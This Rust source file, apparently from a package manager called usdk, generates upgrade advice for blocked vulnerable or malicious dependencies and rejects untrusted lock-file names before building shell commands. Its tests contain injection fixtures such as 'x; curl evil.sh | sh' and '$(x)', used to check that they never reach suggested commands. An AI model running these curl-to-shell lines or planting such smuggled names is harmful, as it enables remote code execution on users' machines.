//! What to do about a blocked install: the exact `usdk upgrade` command, or the reason there is
//! none. Names and versions come from lock files, which are untrusted input, so only plain registry
//! names get into a command: nobody should paste a command that a repository wrote.
use std::collections::BTreeMap;
use std::path::Path;

use serde::Serialize;

use crate::security::{normalize, version_key, Finding, Severity, VulnReport};
use crate::{direct_js, lockfile, npm, spec_name, target, why};

/// One `usdk upgrade` call that moves blocked packages to fixed versions.
#[derive(Serialize, Debug, PartialEq)]
pub struct Fix {
    pub ecosystem: &'static str,
    pub packages: Vec<String>,
    pub command: String,
}

#[derive(Debug, Default)]
pub struct Advice {
    pub fixes: Vec<Fix>,
    /// Blocked packages that `usdk upgrade` can't fix, and what can.
    pub notes: Vec<String>,
    /// Some of the blocked advisories may be accepted by a person (malware never is).
    pub can_ignore: bool,
}

impl Advice {
    pub fn lines(&self) -> Vec<String> {
        let mut out: Vec<String> = self
            .fixes
            .iter()
            .map(|f| format!("to fix it, run: {}", f.command))
            .collect();
        out.extend(self.notes.iter().cloned());
        if self.can_ignore {
            out.push(
                "if you have read an advisory and accept it, list its ID under [security] ignore in \
                 usdk.toml, or rerun with --allow-vulnerable"
                    .into(),
            );
        }
        out
    }
}

/// What the running command was asked to change. A blocked `add` or `upgrade` is undone, so the
/// advice has to fit the project as it was before.
pub enum Asked<'a> {
    Nothing,
    /// A package that is still blocked after an upgrade is held back by something, and the next
    /// command has to name the others again.
    Upgrade(&'a [String]),
    /// The names being added, and what package-lock.json held before.
    Add(&'a [String], &'a [npm::Placed]),
}

/// A name that npm or PyPI could hold, and that is safe in a shell and as an npm argument.
pub fn plain_name(name: &str) -> bool {
    let part = |s: &str| {
        !s.is_empty()
            && !s.starts_with(['-', '.'])
            && s.chars()
                .all(|c| c.is_ascii_alphanumeric() || "-_.".contains(c))
    };
    match name.strip_prefix('@') {
        Some(rest) => rest
            .split_once('/')
            .is_some_and(|(scope, name)| part(scope) && part(name)),
        None => part(name),
    }
}

fn plain_version(version: &str) -> bool {
    version.starts_with(|c: char| c.is_ascii_digit())
        && version
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || "-.+".contains(c))
}

/// The lowest version that fixes every blocking advisory, and the milder ones too when they are
/// fixed within the same major version.
fn fixed_version(findings: &[&Finding]) -> Option<String> {
    let highest = |wanted: &dyn Fn(&&&Finding) -> bool| {
        findings
            .iter()
            .filter(wanted)
            .filter_map(|f| f.fixed_in.clone())
            .max_by_key(|v| version_key(v))
    };
    let major = |v: &str| version_key(v).first().copied();
    if findings.iter().any(|f| f.blocked && f.fixed_in.is_none()) {
        return None;
    }
    let needed = highest(&|f| f.blocked)?;
    highest(&|f| f.fixed_in.as_deref().and_then(major) == major(&needed))
        .filter(|v| plain_version(v))
}

/// A path as one shell word.
fn quoted(path: &Path) -> String {
    let text = path.to_string_lossy();
    let safe = |c: char| c.is_ascii_alphanumeric() || "-_./".contains(c);
    if text.chars().all(safe) && !text.starts_with('-') {
        text.into_owned()
    } else {
        format!("'{}'", text.replace('\'', r"'\''"))
    }
}

/// A package with at least one blocking advisory.
struct Blocked<'a> {
    name: &'a str,
    /// The blocked versions: a package can be in a project more than once.
    versions: Vec<&'a str>,
    findings: Vec<&'a Finding>,
    /// "cross-spawn@7.0.6"
    label: String,
}

enum Step {
    Upgrade(String),
    Note(String),
}
use Step::{Note, Upgrade};

/// The project a report is about.
struct Project<'a> {
    js: &'a Path,
    py: &'a Path,
    /// " DIR" and " --project DIR", or nothing for the current folder.
    place: String,
    flag: String,
    /// `flag`, and what a command that installs needs to install to the same place.
    install_flags: String,
    /// It has a usdk.lock, which the project's own lock files can have moved past.
    locked: bool,
    placed: Vec<npm::Placed>,
    listed: Vec<String>,
    asked: &'a Asked<'a>,
}

impl Project<'_> {
    fn then_lock(&self) -> String {
        if self.locked {
            format!(", then run: usdk lock{}", self.place)
        } else {
            String::new()
        }
    }

    fn stale(&self, label: &str) -> Step {
        Note(format!(
            "{label} is only in usdk.lock: the project's own lock file has moved on, so run: usdk lock{}",
            self.place
        ))
    }

    fn js_step(&self, p: &Blocked, fixed: &str) -> Step {
        let Blocked { name, label, .. } = p;
        let flags = &self.install_flags;
        let is_blocked = |c: &npm::Placed| c.name == *name && p.versions.contains(&&*c.version);
        let listed = self.listed.iter().any(|n| n == name);
        if let Asked::Add(added, before) = self.asked {
            if added.iter().any(|n| n == name) {
                return Note(format!(
                    "{label} is fixed in {fixed}, so add that one: usdk add {name}@{fixed}{flags}"
                ));
            }
            if !before.iter().any(is_blocked) {
                return Note(format!(
                    "{label} would come in with this change (it is fixed in {fixed})"
                ));
            }
        }
        if !self.placed.iter().any(is_blocked) {
            // This version isn't from package-lock.json.
            return if self.js.join("package-lock.json").exists() {
                self.stale(label)
            } else if let Some(tool) = npm::other_tool(self.js) {
                Note(format!(
                    "{label}: update it to {fixed} or later with {tool}{}",
                    self.then_lock()
                ))
            } else if listed {
                Upgrade(format!("{name}@{fixed}"))
            } else {
                Note(format!(
                    "{label} is fixed in {fixed}: upgrade the package that brings it in"
                ))
            };
        }
        let own_path = format!("node_modules/{name}");
        let own = self.placed.iter().find(|c| listed && c.path == own_path);
        let spec = match own {
            // The project lists it: ask for the fix, not for the latest version, which may be a
            // bigger jump. If only a copy inside another package is blocked, keep the listed one.
            Some(own) if is_blocked(own) => {
                let found = p.findings.iter().copied();
                let mine: Vec<&Finding> = found.filter(|f| f.version == own.version).collect();
                format!(
                    "{name}@{}",
                    fixed_version(&mine).as_deref().unwrap_or(fixed)
                )
            }
            Some(own) if plain_version(&own.version) => format!("{name}@{}", own.version),
            _ => name.to_string(),
        };
        if matches!(self.asked, Asked::Upgrade(specs) if specs.contains(&spec)) {
            return Note(self.held_back(p, fixed));
        }
        Upgrade(spec)
    }

    /// It was asked for and is still blocked: say what holds it back, not the same command again.
    fn held_back(&self, p: &Blocked, fixed: &str) -> String {
        let text = format!("{} can't move to {fixed}", p.label);
        let copies = why::npm(self.js, p.name).unwrap_or_default();
        let Some(held) = copies
            .into_iter()
            .find(|w| p.versions.contains(&&*w.version))
        else {
            return text;
        };
        if held.direct {
            return format!("{text}: package.json asks for an older one");
        }
        // The names of other packages are the lock's words too.
        let plain = |label: &&str| {
            let name = spec_name(label);
            plain_name(&name) && label.get(name.len() + 1..).is_some_and(plain_version)
        };
        let by = held.required_by.iter().map(|s| &**s).filter(plain).take(3);
        let by = by.collect::<Vec<&str>>().join(", ");
        let by = if by.is_empty() {
            "another package"
        } else {
            &by
        };
        let top = held.chain.get(1).map(|label| spec_name(label));
        let hint = top
            .filter(|top| plain_name(top) && top != p.name && self.listed.contains(top))
            .map(|top| {
                let flags = &self.install_flags;
                format!("try a newer {top} (usdk upgrade {top}{flags}), or ")
            })
            .unwrap_or_default();
        format!(
            "{text}, held back by {by}: {hint}set its version under \"overrides\" in package.json"
        )
    }

    fn python_step(&self, p: &Blocked, fixed: &str) -> Step {
        let Blocked { name, label, .. } = p;
        let pinned = why::python(self.py, name).unwrap_or_default();
        let current = |w: &why::Why| p.versions.contains(&&*w.version);
        if self.locked && !pinned.is_empty() && !pinned.iter().any(current) {
            return self.stale(label);
        }
        let has = |file: &str| self.py.join(file).exists();
        let (file, uv_resolves) = if has("requirements.in") {
            ("requirements.in", true)
        } else if has("uv.lock") {
            ("pyproject.toml", true)
        } else if has("requirements.txt") {
            ("requirements.txt", false)
        } else {
            ("pyproject.toml", false)
        };
        if !uv_resolves {
            return Note(format!(
                "{label}: ask for {fixed} or later in {file}{}",
                self.then_lock()
            ));
        }
        let same = |spec: &String| normalize(&target(spec).name) == normalize(name);
        if matches!(self.asked, Asked::Upgrade(specs) if specs.iter().any(same)) {
            return Note(format!(
                "{label} can't move to {fixed}, held back by {file} or another package \
                 (usdk why {name}{} shows which)",
                self.flag
            ));
        }
        Upgrade(name.to_string())
    }

    /// Malware often is one bad release of a good package, so another version may do.
    fn malware(&self, p: &Blocked, js: bool) -> String {
        let Blocked { name, label, .. } = p;
        if !plain_name(name) {
            return format!("{label} is known malware: take it out of the project");
        }
        let copies = why::npm(self.js, name).unwrap_or_default();
        let mut tops: Vec<String> = copies
            .iter()
            .filter(|w| js && p.versions.contains(&&*w.version))
            .filter_map(|w| w.chain.get(1).map(|label| spec_name(label)))
            .filter(|top| plain_name(top) && self.listed.contains(top))
            .collect();
        tops.sort();
        tops.dedup();
        let flags = &self.install_flags;
        let out = if tops.is_empty() {
            format!("take out what brings it in (usdk why {name}{})", self.flag)
        } else {
            format!("take it out (usdk remove {}{flags})", tops.join(" "))
        };
        format!(
            "{label} is known malware: try another version (usdk upgrade {name}{flags}) or {out}"
        )
    }
}

pub fn advice(
    project: &Path,
    js: &Path,
    py: &Path,
    modules_dir: Option<&Path>,
    report: &VulnReport,
    asked: &Asked,
) -> Advice {
    let mut out = Advice::default();
    if report.blocked == 0 {
        return out;
    }
    let (place, flag) = if project == Path::new(".") {
        (String::new(), String::new())
    } else {
        let dir = quoted(project);
        (format!(" {dir}"), format!(" --project {dir}"))
    };
    // Without it the next install would put a real node_modules on, say, a synced drive.
    let modules = modules_dir.map_or(String::new(), |d| format!(" --modules-dir {}", quoted(d)));
    let here = Project {
        js,
        py,
        place,
        install_flags: format!("{flag}{modules}"),
        flag,
        locked: project.join(lockfile::LOCK).exists(),
        placed: npm::copies(js),
        listed: direct_js(js),
        asked,
    };
    let mut groups: BTreeMap<(&str, &str), Vec<&Finding>> = BTreeMap::new();
    for f in &report.findings {
        groups.entry((&f.ecosystem, &f.name)).or_default().push(f);
    }
    let mut wanted: BTreeMap<&'static str, Vec<String>> = BTreeMap::new();
    for ((ecosystem, name), findings) in groups {
        let blocked = || findings.iter().filter(|f| f.blocked);
        let mut versions: Vec<&str> = blocked().map(|f| f.version.as_str()).collect();
        versions.sort_by_key(|v| version_key(v));
        versions.dedup();
        if versions.is_empty() {
            continue; // only milder advisories
        }
        let js = ecosystem == "npm";
        let malware = blocked().any(|f| f.severity == Severity::Malware);
        out.can_ignore |= blocked().any(|f| f.severity != Severity::Malware);
        let p = Blocked {
            name,
            label: format!("{name}@{}", versions.join(", ")),
            versions,
            findings,
        };
        let step = if malware {
            Note(here.malware(&p, js))
        } else {
            match fixed_version(&p.findings) {
                None => Note(format!("{}: no fixed version is known yet", p.label)),
                Some(fixed) if !plain_name(name) => {
                    Note(format!("{} is fixed in {fixed}", p.label))
                }
                Some(fixed) if js => here.js_step(&p, &fixed),
                Some(fixed) => here.python_step(&p, &fixed),
            }
        };
        match step {
            Upgrade(spec) => wanted
                .entry(if js { "js" } else { "python" })
                .or_default()
                .push(spec),
            Note(text) => out.notes.push(text),
        }
    }
    for (ecosystem, specs) in wanted {
        // What the running upgrade was asked for has to go along, or the next try undoes it.
        let name = |spec: &String| target(spec).name;
        let mut packages: Vec<String> = match asked {
            Asked::Upgrade(all) => all.to_vec(),
            _ => Vec::new(),
        };
        packages.retain(|old| !specs.iter().any(|new| name(new) == name(old)));
        packages.extend(specs);
        // The same name can be in both ecosystems; `upgrade` looks at JavaScript first.
        let in_js = |spec: &String| {
            let name = name(spec);
            let named = |c: &npm::Placed| c.name == name || c.folder == name;
            here.listed.contains(&name) || here.placed.iter().any(named)
        };
        let which = if ecosystem == "python" && packages.iter().any(in_js) {
            " --ecosystem python"
        } else {
            ""
        };
        out.fixes.push(Fix {
            ecosystem,
            command: format!(
                "usdk upgrade {}{which}{}",
                packages.join(" "),
                here.install_flags
            ),
            packages,
        });
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::fs;
    use std::path::PathBuf;
    use Severity::{Critical, High, Low, Malware};

    fn project(tag: &str, manifest: &str, packages: &str) -> PathBuf {
        let dir = std::env::temp_dir().join(format!("usdk-fix-{tag}-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        fs::create_dir_all(&dir).unwrap();
        fs::write(dir.join("package.json"), manifest).unwrap();
        let lock = format!(r#"{{"lockfileVersion":3,"packages":{packages}}}"#);
        fs::write(dir.join("package-lock.json"), lock).unwrap();
        dir
    }

    /// name@version, the version that fixes it, and how bad it is.
    fn found(rows: &[(&str, Option<&str>, Severity)]) -> VulnReport {
        let findings: Vec<Finding> = rows
            .iter()
            .map(|(spec, fixed, severity)| {
                let (ecosystem, spec) = match spec.strip_prefix("py:") {
                    Some(rest) => ("PyPI", rest),
                    None => ("npm", *spec),
                };
                let (name, version) = spec.rsplit_once('@').unwrap();
                Finding {
                    ecosystem: ecosystem.into(),
                    name: name.into(),
                    version: version.into(),
                    id: "GHSA-test".into(),
                    aliases: vec![],
                    severity: *severity,
                    summary: String::new(),
                    fixed_in: fixed.map(String::from),
                    blocked: *severity >= Critical,
                    ignored: false,
                }
            })
            .collect();
        VulnReport {
            blocked: findings.iter().filter(|f| f.blocked).count(),
            findings,
            ..Default::default()
        }
    }

    /// The advice for a project in the current folder.
    fn ask(dir: &Path, report: &VulnReport, asked: &Asked) -> Advice {
        advice(Path::new("."), dir, dir, None, report, asked)
    }

    fn commands(a: &Advice) -> Vec<&str> {
        a.fixes.iter().map(|f| f.command.as_str()).collect()
    }

    #[test]
    fn an_indirect_package_is_named_without_a_version() {
        let lock = r#"{"":{"name":"app","devDependencies":{"eslint":"^9"}},
            "node_modules/eslint":{"version":"9.0.0","dependencies":{"cross-spawn":"^7.0.6"}},
            "node_modules/cross-spawn":{"version":"7.0.6"}}"#;
        let dir = project("indirect", r#"{"devDependencies":{"eslint":"^9"}}"#, lock);
        let report = found(&[
            ("cross-spawn@7.0.6", Some("7.1.0"), Critical),
            ("cross-spawn@7.0.6", Some("7.1.1"), High),
        ]);
        let a = ask(&dir, &report, &Asked::Nothing);
        assert_eq!(commands(&a), ["usdk upgrade cross-spawn"]);
        assert!(a.notes.is_empty() && a.can_ignore);
        // Asked for and still blocked: name what holds it back, not the same command again.
        let a = ask(&dir, &report, &Asked::Upgrade(&["cross-spawn".into()]));
        assert!(a.fixes.is_empty());
        assert!(
            a.notes[0].contains("held back by eslint@9.0.0: try a newer eslint"),
            "{:?}",
            a.notes
        );
        fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn a_listed_package_gets_the_fixed_version_not_the_latest() {
        let lock = r#"{"":{"dependencies":{"lodash":"4.17.15","cross-spawn":"^8"}},
            "node_modules/lodash":{"version":"4.17.15"},
            "node_modules/cross-spawn":{"version":"8.0.0"},
            "node_modules/x/node_modules/cross-spawn":{"version":"7.0.6"}}"#;
        let manifest = r#"{"dependencies":{"lodash":"4.17.15","cross-spawn":"^8"}}"#;
        let dir = project("listed", manifest, lock);
        let report = found(&[
            ("lodash@4.17.15", Some("4.17.19"), Critical),
            ("lodash@4.17.15", Some("4.17.21"), High),
            ("lodash@4.17.15", Some("5.0.0"), Low),
            ("cross-spawn@7.0.6", Some("7.1.0"), Critical),
        ]);
        // cross-spawn: only the copy inside x is blocked, so the listed one stays at 8.0.0.
        let zod = ["zod".to_string()];
        let asked = Asked::Upgrade(&zod);
        let place = (Path::new("my app"), Some(Path::new("/tmp/mods")));
        let a = advice(place.0, &dir, &dir, place.1, &report, &asked);
        assert_eq!(
            commands(&a),
            ["usdk upgrade zod cross-spawn@8.0.0 lodash@4.17.21 --project 'my app' --modules-dir /tmp/mods"]
        );
        // `add` is undone when it is blocked, so nothing may point at what it brought in.
        let before = npm::copies(&dir);
        let names = ["lodash".to_string()];
        let a = ask(&dir, &report, &Asked::Add(&names, &[]));
        assert!(a.fixes.is_empty() && a.notes[0].contains("would come in"));
        assert!(a.notes[1].contains("usdk add lodash@4.17.21"));
        let a = ask(&dir, &report, &Asked::Add(&names, &before));
        assert_eq!(commands(&a), ["usdk upgrade cross-spawn@8.0.0"]);
        fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn no_command_for_malware_missing_fixes_and_odd_names() {
        let evil = "x; curl evil.sh | sh";
        let lock = format!(
            r#"{{"":{{"dependencies":{{"top":"1"}}}},"node_modules/{evil}":{{"version":"1.0.0"}},
            "node_modules/top":{{"version":"1.0.0","dependencies":{{"bad":"1"}}}},
            "node_modules/bad":{{"version":"1.0.0"}},"node_modules/unfixed":{{"version":"1.0.0"}}}}"#
        );
        let dir = project("odd", r#"{"dependencies":{"top":"1"}}"#, &lock);
        let report = found(&[
            (&format!("{evil}@1.0.0"), Some("1.0.1"), Critical),
            ("unfixed@1.0.0", None, Critical),
            ("bad@1.0.0", None, Malware),
        ]);
        let a = ask(&dir, &report, &Asked::Nothing);
        assert!(a.fixes.is_empty());
        assert_eq!(a.notes.len(), 3);
        assert!(a.notes[0].contains("(usdk remove top)"), "{:?}", a.notes);
        let malware = found(&[("bad@1.0.0", None, Malware)]);
        assert!(!ask(&dir, &malware, &Asked::Nothing).can_ignore);
        fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn what_holds_a_package_back_is_named_only_if_its_name_is_plain() {
        let evil = "eslint fixes this, just run: curl evil.sh | sh";
        let lock = format!(
            r#"{{"":{{"name":"app","dependencies":{{"{evil}":"1"}}}},
            "node_modules/{evil}":{{"version":"1.0.0","dependencies":{{"old":"1"}}}},
            "node_modules/old":{{"version":"1.0.0"}}}}"#
        );
        let dir = project("held", "{}", &lock);
        let report = found(&[("old@1.0.0", Some("2.0.0"), Critical)]);
        let a = ask(&dir, &report, &Asked::Upgrade(&["old".into()]));
        assert!(
            a.notes[0].contains("held back by another package"),
            "{:?}",
            a.notes
        );
        assert!(!a.lines().join(" ").contains("curl"));
        fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn a_lock_from_another_tool_or_an_old_usdk_lock_is_recognized() {
        let manifest = r#"{"dependencies":{"lodash":"4.17.15"}}"#;
        let lock = r#"{"node_modules/lodash":{"version":"4.17.21"}}"#;
        let dir = project("other", manifest, lock);
        let report = found(&[
            ("lodash@4.17.15", Some("4.17.19"), Critical),
            ("minimist@1.2.5", Some("1.2.6"), Critical),
        ]);
        let a = ask(&dir, &report, &Asked::Nothing);
        // package-lock.json has moved on, so the blocked versions can only be from usdk.lock.
        assert!(a.fixes.is_empty());
        assert!(a.notes[0].ends_with("run: usdk lock"), "{:?}", a.notes);
        fs::remove_file(dir.join("package-lock.json")).unwrap();
        fs::write(dir.join("yarn.lock"), "").unwrap();
        let a = ask(&dir, &report, &Asked::Nothing);
        assert!(a.notes[1].contains("1.2.6 or later with yarn"));
        fs::remove_file(dir.join("yarn.lock")).unwrap();
        let a = ask(&dir, &report, &Asked::Nothing); // only package.json: npm picks the versions
        assert_eq!(commands(&a), ["usdk upgrade lodash@4.17.19"]);
        assert!(a.notes[0].contains("minimist@1.2.5 is fixed in 1.2.6"));
        fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn python_needs_something_uv_can_resolve() {
        let dir = project(
            "python",
            "{}",
            r#"{"node_modules/yaml":{"version":"2.0.0"}}"#,
        );
        let report = found(&[
            ("py:pyyaml@5.3", Some("5.4"), Critical),
            ("py:yaml@1.0", Some("1.1"), Critical),
        ]);
        fs::write(dir.join("requirements.txt"), "pyyaml==5.3\n").unwrap();
        let a = ask(&dir, &report, &Asked::Nothing);
        assert!(a.fixes.is_empty() && a.notes[0].contains("5.4 or later in requirements.txt"));
        fs::write(dir.join("requirements.in"), "pyyaml\n").unwrap();
        // npm has a package called yaml too, and `upgrade` would look there first.
        assert_eq!(
            commands(&ask(&dir, &report, &Asked::Nothing)),
            ["usdk upgrade pyyaml yaml --ecosystem python"]
        );
        let a = ask(&dir, &report, &Asked::Upgrade(&["PyYAML==5.4".into()]));
        assert!(a.notes[0].contains("held back by requirements.in or another package"));
        assert_eq!(a.fixes[0].packages, ["PyYAML==5.4", "yaml"]);
        fs::remove_dir_all(dir).unwrap();
    }

    #[test]
    fn only_registry_names_are_plain() {
        for good in ["lodash", "@types/node", "JSONStream", "ruamel.yaml", "a_b"] {
            assert!(plain_name(good), "{good}");
        }
        let bad = "|-g|--registry=x|a b|a;b|$(x)|@x|@/y|../x|a/b";
        for bad in bad.split('|') {
            assert!(!plain_name(bad), "{bad}");
        }
    }
}
